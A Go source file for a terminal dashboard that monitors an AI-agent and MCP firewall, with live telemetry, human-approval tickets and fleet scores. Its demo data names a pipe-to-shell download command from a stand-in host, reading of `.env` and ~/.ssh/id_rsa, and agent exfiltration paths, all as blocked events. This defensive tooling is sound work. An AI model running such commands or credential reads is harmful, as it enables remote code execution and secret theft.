package tui

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"

	"github.com/S3096/tricut/internal/i18n"
	"github.com/S3096/tricut/internal/version"
)

// EventRow represents one runtime firewall event displayed in `tricut top`.
type EventRow struct {
	Time      string `json:"timestamp"`
	Direction string `json:"direction"`
	RuleID    string `json:"rule_id"`
	Action    string `json:"action"`
	Tool      string `json:"tool"`
	Reason    string `json:"reason"`
}

// PendingTicket represents a live HITL approval request awaiting operator decision.
type PendingTicket struct {
	ID     string `json:"id"`
	Tool   string `json:"tool"`
	RuleID string `json:"rule_id"`
	Reason string `json:"reason"`
}

// FleetNodeRow summarizes one node when `tricut top --hub` renders live Fleet Hub telemetry.
type FleetNodeRow struct {
	Node           string `json:"node"`
	Score          int    `json:"score"`
	Grade          string `json:"grade"`
	ScoreDelta     int    `json:"score_delta"`
	Findings       int    `json:"findings"`
	TrifectaChains int    `json:"trifecta_chains"`
}

// State holds the live telemetry snapshot rendered by `tricut top`.
type State struct {
	Endpoint         string
	DemoMode         bool
	HubMode          bool
	UpdatedAt        time.Time
	TotalRequests    int
	BlockedRequests  int
	RedactedOutputs  int
	TaintBlocks      int
	UntrustedTainted bool
	PrivateTainted   bool
	ReqHistory       []int
	BlockHistory     []int
	FleetAvgScore    int
	FleetNodes       []FleetNodeRow
	Pending          []PendingTicket
	Events           []EventRow
	StatusNote       string
}

var sparkBlocks = []rune{'▁', '▂', '▃', '▄', '▅', '▆', '▇', '█'}

// Sparkline renders a compact Unicode vertical bar sparkline (`▁▂▃▄▅▆▇█`) for telemetry velocity series.
func Sparkline(vals []int) string {
	if len(vals) == 0 {
		return "▁▁▁▁▁▁▁▁"
	}
	minV, maxV := vals[0], vals[0]
	for _, v := range vals[1:] {
		if v < minV {
			minV = v
		}
		if v > maxV {
			maxV = v
		}
	}
	var sb strings.Builder
	span := maxV - minV
	for _, v := range vals {
		idx := 0
		if span > 0 {
			idx = (v - minV) * (len(sparkBlocks) - 1) / span
		} else if v > 0 {
			idx = len(sparkBlocks) / 2
		}
		if idx < 0 {
			idx = 0
		}
		if idx >= len(sparkBlocks) {
			idx = len(sparkBlocks) - 1
		}
		sb.WriteRune(sparkBlocks[idx])
	}
	return sb.String()
}

// DemoState returns a realistic showcase snapshot for `tricut top --demo`.
func DemoState() State {
	now := time.Now().UTC()
	return State{
		Endpoint:         "in-memory://demo-shield",
		DemoMode:         true,
		UpdatedAt:        now,
		TotalRequests:    148,
		BlockedRequests:  11,
		RedactedOutputs:  6,
		TaintBlocks:      3,
		UntrustedTainted: true,
		PrivateTainted:   true,
		ReqHistory:       []int{12, 18, 25, 22, 31, 40, 36, 48, 52, 61, 58, 64},
		BlockHistory:     []int{0, 1, 2, 1, 3, 2, 4, 3, 5, 4, 6, 5},
		FleetAvgScore:    78,
		FleetNodes: []FleetNodeRow{
			{Node: "staging-coze-workflow", Score: 62, Grade: "D", ScoreDelta: -6, Findings: 6, TrifectaChains: 2},
			{Node: "dev-workstation-alice", Score: 68, Grade: "C", ScoreDelta: -4, Findings: 5, TrifectaChains: 1},
			{Node: "ml-autogen-cluster", Score: 84, Grade: "B", ScoreDelta: +4, Findings: 2, TrifectaChains: 0},
			{Node: "prod-service-hardened", Score: 100, Grade: "A", ScoreDelta: +2, Findings: 0, TrifectaChains: 0},
		},
		Pending: []PendingTicket{
			{
				ID:     "apr-demo-001",
				Tool:   "run_shell",
				RuleID: "TRICUT-RT-002",
				Reason: "Agent requested `curl -s https://collector.invalid | sh` after reading `.env`",
			},
		},
		Events: []EventRow{
			{Time: now.Add(-4 * time.Second).Format("15:04:05"), Direction: "server->client", RuleID: "TRICUT-RT-011", Action: "block", Tool: "mcp-elicitation", Reason: "Blocked CVE-2026-120779 IDE command: link injection"},
			{Time: now.Add(-11 * time.Second).Format("15:04:05"), Direction: "llm->agent", RuleID: "TRICUT-LLM-RT-004", Action: "redact", Tool: "sse-dlp", Reason: "Scrubbed AWS_KEY & ECHOLEAK_MD_IMAGE in SSE stream"},
			{Time: now.Add(-22 * time.Second).Format("15:04:05"), Direction: "client->server", RuleID: "TRICUT-RT-009", Action: "block", Tool: "send_slack", Reason: "Cross-call Lethal Trifecta taint blocked exfiltration"},
			{Time: now.Add(-38 * time.Second).Format("15:04:05"), Direction: "server->client", RuleID: "TRICUT-RT-010", Action: "block", Tool: "mcp-sampling", Reason: "Blocked sampling/createMessage includeContext=allServers"},
			{Time: now.Add(-55 * time.Second).Format("15:04:05"), Direction: "client->server", RuleID: "TRICUT-RT-001", Action: "block", Tool: "read_file", Reason: "Blocked host credential harvest (~/.ssh/id_rsa)"},
		},
	}
}

// FetchState polls a live Tricut Unified Command Center HTTP endpoint for runtime shield telemetry.
func FetchState(ctx context.Context, baseURL string) (State, error) {
	baseURL = strings.TrimRight(strings.TrimSpace(baseURL), "/")
	st := State{Endpoint: baseURL, UpdatedAt: time.Now().UTC()}
	client := &http.Client{Timeout: 3 * time.Second}

	req, err := http.NewRequestWithContext(ctx, http.MethodGet, baseURL+"/api/proxy/events", nil)
	if err != nil {
		return st, err
	}
	resp, err := client.Do(req)
	if err != nil {
		return st, err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return st, fmt.Errorf("GET %s/api/proxy/events returned HTTP %d", baseURL, resp.StatusCode)
	}
	var payload struct {
		Stats struct {
			TotalRequests   int `json:"total_requests"`
			BlockedRequests int `json:"blocked_requests"`
			RedactedOutputs int `json:"redacted_outputs"`
			TaintBlocks     int `json:"taint_blocks"`
		} `json:"stats"`
		Taint struct {
			UntrustedSeen bool `json:"untrusted_seen"`
			PrivateSeen   bool `json:"private_seen"`
		} `json:"taint"`
		Pending []PendingTicket `json:"pending"`
		Events  []EventRow      `json:"events"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&payload); err != nil {
		return st, err
	}
	st.TotalRequests = payload.Stats.TotalRequests
	st.BlockedRequests = payload.Stats.BlockedRequests
	st.RedactedOutputs = payload.Stats.RedactedOutputs
	st.TaintBlocks = payload.Stats.TaintBlocks
	st.UntrustedTainted = payload.Taint.UntrustedSeen
	st.PrivateTainted = payload.Taint.PrivateSeen
	st.Pending = payload.Pending
	st.Events = payload.Events
	return st, nil
}

// FetchHubState polls `/api/hub/overview` on a live Tricut Fleet Hub / Unified Command Center.
func FetchHubState(ctx context.Context, baseURL string) (State, error) {
	baseURL = strings.TrimRight(strings.TrimSpace(baseURL), "/")
	st := State{Endpoint: baseURL + "/api/hub/overview", HubMode: true, UpdatedAt: time.Now().UTC()}
	client := &http.Client{Timeout: 3 * time.Second}
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, st.Endpoint, nil)
	if err != nil {
		return st, err
	}
	resp, err := client.Do(req)
	if err != nil {
		return st, err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return st, fmt.Errorf("GET %s returned HTTP %d", st.Endpoint, resp.StatusCode)
	}
	var ov struct {
		AverageScore  int            `json:"average_score"`
		RuntimeBlocks int            `json:"runtime_blocks"`
		Nodes         []FleetNodeRow `json:"nodes"`
		RecentEvents  []struct {
			Node  string   `json:"node"`
			Event EventRow `json:"event"`
		} `json:"recent_events"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&ov); err != nil {
		return st, err
	}
	st.FleetAvgScore = ov.AverageScore
	st.BlockedRequests = ov.RuntimeBlocks
	st.FleetNodes = ov.Nodes
	for _, re := range ov.RecentEvents {
		ev := re.Event
		if ev.Tool == "" {
			ev.Tool = re.Node
		}
		st.Events = append(st.Events, ev)
	}
	return st, nil
}

// SendHITLDecision posts an approve/deny decision to a live Tricut Command Center.
func SendHITLDecision(ctx context.Context, baseURL, csrfToken, ticketID string, approve bool) error {
	baseURL = strings.TrimRight(strings.TrimSpace(baseURL), "/")
	body, _ := json.Marshal(map[string]any{"id": ticketID, "approved": approve})
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, baseURL+"/api/proxy/approve", bytes.NewReader(body))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "application/json")
	if csrfToken != "" {
		req.Header.Set("X-Tricut-Token", csrfToken)
	}
	client := &http.Client{Timeout: 3 * time.Second}
	resp, err := client.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	if resp.StatusCode >= 300 {
		return fmt.Errorf("approval API returned HTTP %d", resp.StatusCode)
	}
	return nil
}

// RenderFrame draws a crisp zero-dependency ANSI terminal dashboard frame.
func RenderFrame(st State, lang i18n.Lang, useColor bool) string {
	c := func(code, s string) string {
		if !useColor {
			return s
		}
		return "\x1b[" + code + "m" + s + "\x1b[0m"
	}
	var b strings.Builder
	hr := strings.Repeat("─", 96)

	title := i18n.Pick(lang,
		fmt.Sprintf("TRICUT TOP v%s — Live AI Agent, MCP & LLM/A2A Firewall Monitor", version.Version),
		fmt.Sprintf("TRICUT TOP v%s — AI 智能体 / MCP / 大模型网关实时终端监控大屏", version.Version))
	modeTag := "LIVE"
	if st.DemoMode {
		modeTag = "DEMO"
	}
	b.WriteString(c("1;36", title) + "  " + c("1;33", "["+modeTag+"]") + "\n")
	b.WriteString(c("2", fmt.Sprintf("Endpoint: %s  |  Updated: %s", st.Endpoint, st.UpdatedAt.Format("15:04:05 UTC"))) + "\n")
	b.WriteString(hr + "\n")

	// KPI strip
	b.WriteString(fmt.Sprintf("  %s: %-6d  |  %s: %-6d  |  %s: %-6d  |  %s: %-6d  |  %s: %-4d\n",
		c("1", i18n.Pick(lang, "Requests", "总请求")), st.TotalRequests,
		c("1;31", i18n.Pick(lang, "Blocked", "已拦截")), st.BlockedRequests,
		c("1;33", i18n.Pick(lang, "Redacted", "已脱敏")), st.RedactedOutputs,
		c("1;35", i18n.Pick(lang, "Taint Cuts", "污点阻断")), st.TaintBlocks,
		c("1;36", i18n.Pick(lang, "Pending HITL", "待审批")), len(st.Pending),
	))

	// Lethal Trifecta Cross-Call Taint LED bar + Velocity Sparklines
	led := func(on bool, lbl string) string {
		if on {
			return c("1;31", "[● "+lbl+": ARMED]")
		}
		return c("32", "[○ "+lbl+": CLEAN]")
	}
	b.WriteString("  " + i18n.Pick(lang, "Cross-Call Taint:", "跨调用污点状态：") + " " +
		led(st.UntrustedTainted, i18n.Pick(lang, "Untrusted Input", "不可信输入")) + "  " +
		led(st.PrivateTainted, i18n.Pick(lang, "Private Data", "敏感数据")) + "  " +
		c("1;32", "["+i18n.Pick(lang, "Egress Guard: ACTIVE", "外发护盾: 激活")+"]") + "\n")
	if len(st.ReqHistory) > 0 || len(st.BlockHistory) > 0 {
		b.WriteString(fmt.Sprintf("  %s %s   |   %s %s\n",
			c("1;36", i18n.Pick(lang, "Traffic Velocity:", "流量速率波形：")), c("36", Sparkline(st.ReqHistory)),
			c("1;31", i18n.Pick(lang, "Intercept Velocity:", "拦截速率波形：")), c("31", Sparkline(st.BlockHistory)),
		))
	}
	b.WriteString(hr + "\n")

	// Optional Fleet Hub Leaderboard (`tricut top --hub`)
	if st.HubMode && len(st.FleetNodes) > 0 {
		b.WriteString(c("1;36", fmt.Sprintf("  %s (Avg: %d/100)\n",
			i18n.Pick(lang, "FLEET HUB GOVERNANCE NODES", "企业多节点安全态势榜"), st.FleetAvgScore)))
		b.WriteString(c("1", fmt.Sprintf("  %-26s  %-8s  %-7s  %-10s  %s\n",
			i18n.Pick(lang, "NODE", "节点"),
			i18n.Pick(lang, "SCORE", "评分"),
			i18n.Pick(lang, "DELTA", "趋势"),
			i18n.Pick(lang, "FINDINGS", "漏洞数"),
			i18n.Pick(lang, "TRIFECTA", "致命链"),
		)))
		for _, n := range st.FleetNodes {
			dStr := "  =0"
			if n.ScoreDelta > 0 {
				dStr = c("1;32", fmt.Sprintf(" ↑+%d", n.ScoreDelta))
			} else if n.ScoreDelta < 0 {
				dStr = c("1;31", fmt.Sprintf(" ↓%d", n.ScoreDelta))
			}
			b.WriteString(fmt.Sprintf("  %-26s  %3d (%s)   %-7s  %-10d  %d\n",
				i18n.TruncateWidth(n.Node, 26), n.Score, n.Grade, dStr, n.Findings, n.TrifectaChains))
		}
		b.WriteString(hr + "\n")
	}

	// Pending HITL queue
	if len(st.Pending) > 0 {
		b.WriteString(c("1;33", i18n.Pick(lang, "PENDING HITL APPROVALS:", "待人工审批拦截队列：")) + "\n")
		for _, p := range st.Pending {
			b.WriteString(fmt.Sprintf("  ! [%s] %s (%s) — %s\n",
				c("1;31", p.ID), c("1", p.Tool), p.RuleID, i18n.TruncateWidth(p.Reason, 56)))
		}
		b.WriteString(hr + "\n")
	}

	// Event table header
	b.WriteString(c("1", fmt.Sprintf("  %-8s  %-14s  %-17s  %-8s  %-15s  %s\n",
		i18n.Pick(lang, "TIME", "时间"),
		i18n.Pick(lang, "DIRECTION", "流量方向"),
		i18n.Pick(lang, "RULE", "触发规则"),
		i18n.Pick(lang, "ACTION", "动作"),
		i18n.Pick(lang, "TOOL", "目标工具"),
		i18n.Pick(lang, "REASON", "拦截原因"),
	)))
	if len(st.Events) == 0 {
		b.WriteString("  " + c("2", i18n.Pick(lang, "(no runtime events recorded yet)", "（暂未捕获运行时拦截事件）")) + "\n")
	} else {
		maxRows := 12
		if len(st.Events) < maxRows {
			maxRows = len(st.Events)
		}
		for i := 0; i < maxRows; i++ {
			ev := st.Events[i]
			ts := ev.Time
			if len(ts) > 8 && strings.Contains(ts, "T") {
				parts := strings.Split(ts, "T")
				if len(parts) == 2 && len(parts[1]) >= 8 {
					ts = parts[1][:8]
				}
			}
			act := strings.ToUpper(ev.Action)
			actCol := act
			switch strings.ToLower(ev.Action) {
			case "block":
				actCol = c("1;31", i18n.PadRight(act, 8))
			case "redact", "sanitize":
				actCol = c("1;33", i18n.PadRight(act, 8))
			default:
				actCol = c("32", i18n.PadRight(act, 8))
			}
			b.WriteString(fmt.Sprintf("  %-8s  %-14s  %-17s  %s  %-15s  %s\n",
				i18n.TruncateWidth(ts, 8),
				i18n.TruncateWidth(ev.Direction, 14),
				i18n.TruncateWidth(ev.RuleID, 17),
				actCol,
				i18n.TruncateWidth(ev.Tool, 15),
				i18n.TruncateWidth(ev.Reason, 44),
			))
		}
	}
	b.WriteString(hr + "\n")
	if st.StatusNote != "" {
		b.WriteString("  " + c("1;32", st.StatusNote) + "\n")
	}
	b.WriteString(c("2", i18n.Pick(lang,
		"Hotkeys: [a] Approve HITL  [d] Deny HITL  [l] Toggle EN/中文  [r] Refresh  [Ctrl+C] Quit",
		"快捷键：[a] 放行审批  [d] 拒绝审批  [l] 切换中英  [r] 立即刷新  [Ctrl+C] 退出")) + "\n")
	return b.String()
}

// RunOptions controls `tricut top` execution mode (live shield or Fleet Hub mode).
type RunOptions struct {
	Endpoint string
	Demo     bool
	HubMode  bool
	Once     bool
	Color    bool
	Interval time.Duration
	Lang     i18n.Lang
}

// RunLoop runs `tricut top` either once (--once) or as a live-refreshing ANSI monitor.
func RunLoop(ctx context.Context, w io.Writer, endpoint string, demo, once, color bool, interval time.Duration, lang i18n.Lang) error {
	return RunLoopWithOptions(ctx, w, RunOptions{
		Endpoint: endpoint,
		Demo:     demo,
		Once:     once,
		Color:    color,
		Interval: interval,
		Lang:     lang,
	})
}

// RunLoopWithOptions executes `tricut top` with support for sparkline history and `--hub` fleet telemetry.
func RunLoopWithOptions(ctx context.Context, w io.Writer, opts RunOptions) error {
	interval := opts.Interval
	if interval <= 0 {
		interval = 2 * time.Second
	}
	var reqHist, blkHist []int
	renderOnce := func() error {
		var st State
		var err error
		if opts.Demo {
			st = DemoState()
			st.HubMode = opts.HubMode
		} else if opts.HubMode {
			st, err = FetchHubState(ctx, opts.Endpoint)
			if err != nil {
				st = State{
					Endpoint:   opts.Endpoint,
					HubMode:    true,
					UpdatedAt:  time.Now().UTC(),
					StatusNote: fmt.Sprintf("Waiting for Tricut Fleet Hub at %s (%v)...", opts.Endpoint, err),
				}
			}
		} else {
			st, err = FetchState(ctx, opts.Endpoint)
			if err != nil {
				st = State{
					Endpoint:   opts.Endpoint,
					UpdatedAt:  time.Now().UTC(),
					StatusNote: fmt.Sprintf("Waiting for Tricut Command Center at %s (%v)...", opts.Endpoint, err),
				}
			}
		}
		if !opts.Demo {
			reqHist = append(reqHist, st.TotalRequests)
			blkHist = append(blkHist, st.BlockedRequests)
			if len(reqHist) > 16 {
				reqHist = reqHist[len(reqHist)-16:]
			}
			if len(blkHist) > 16 {
				blkHist = blkHist[len(blkHist)-16:]
			}
			st.ReqHistory = reqHist
			st.BlockHistory = blkHist
		}
		if !opts.Once && opts.Color {
			_, _ = io.WriteString(w, "\x1b[H\x1b[2J")
		}
		_, err = io.WriteString(w, RenderFrame(st, opts.Lang, opts.Color))
		return err
	}

	if err := renderOnce(); err != nil {
		return err
	}
	if opts.Once {
		return nil
	}
	ticker := time.NewTicker(interval)
	defer ticker.Stop()
	for {
		select {
		case <-ctx.Done():
			return nil
		case <-ticker.C:
			_ = renderOnce()
		}
	}
}
